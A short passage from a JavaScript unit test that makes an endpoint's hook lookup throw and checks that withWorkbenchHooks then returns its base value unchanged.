    endpoint.hooksFor = () => { throw new Error('broken'); };
    const base = today();
    expect(withWorkbenchHooks(base, SESSION)).toBe(base);
  });
});
